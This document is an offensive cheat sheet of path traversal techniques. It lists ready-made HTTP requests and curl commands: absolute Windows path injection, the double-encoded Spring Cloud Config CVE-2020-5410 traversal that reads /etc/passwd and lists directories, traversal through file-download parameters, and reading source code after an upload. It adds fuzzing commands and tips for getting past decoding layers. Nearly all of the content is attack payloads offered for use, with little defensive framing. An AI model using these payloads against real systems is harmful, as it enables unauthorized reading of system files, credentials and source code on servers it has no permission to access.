# Path Traversal Techniques — Absolute Path Injection, Double-Encoding, and Windows LFI Patterns

## Overview

Collection: absolute Windows path injection, Spring Boot Cloud Config Server CVE-2020-5410 double-encoding traversal with directory listing, Windows path traversal via file download params, source code disclosure via upload-then-read.

---

## Techniques

### Technique 1: Absolute Windows Path Injection via Query Parameter

```http
GET /eam/vib?id=C:/WINDOWS/System32/drivers/etc/hosts HTTP/1.1
Host: target.example.com
```

No traversal needed — absolute paths accepted directly. Look for endpoints passing query value directly to file-read without stripping drive letter prefixes.

### Technique 2: Spring Boot CVE-2020-5410 with Directory Listing

```http
GET /..%252F..%252F..%252F..%252F..%252F..%252Fetc%252Fpasswd%23foo/development HTTP/1.1
Host: target
```

Directory listing (Java-specific):
```http
GET /..%252F..%252F..%252F..%252F..%252F..%252Fetc%23foo/development HTTP/1.1
Host: target
```

### Technique 3: Windows File Download Parameter Traversal

```http
GET /web/product_logo?logo=../../../../../../../../../../WINDOWS/System32/drivers/etc/hosts HTTP/1.1
Host: target
```

Increase `../` count to root. Case-sensitivity test confirms Windows.

### Technique 4: Upload-then-Read Traversal

After upload, modify filename in read request:
```http
POST /DataImport.view HTTP/1.1
Host: target

filename=../../../Auth.aspx
```

---

## Reconnaissance

```bash
# Test absolute path injection
curl -sk "https://target.example.com/eam/vib?id=C:/WINDOWS/System32/drivers/etc/hosts"

# Spring Cloud Config Server (CVE-2020-5410)
curl -s "http://target.example.com/..%252F..%252F..%252F..%252Fetc%252Fpasswd%23foo/development"

# Detect Windows via case sensitivity
curl -s http://target.example.com/Web vs curl -s http://target.example.com/web

# Fuzz file-serving endpoints
ffuf -w /usr/share/wordlists/dirb/common.txt -u "http://target.example.com/FUZZ" -mc 200 -fs 0
```

---

## Notes

- Java traversal allows directory listing when dir specified instead of file — useful for mapping FS without exact filenames
- Double URL-encoding (`%252F`) bypasses Spring Boot first decode layer
- Windows targets identifiable via case-insensitive path handling
- Error pages may disclose full webroot path → precise traversal depth
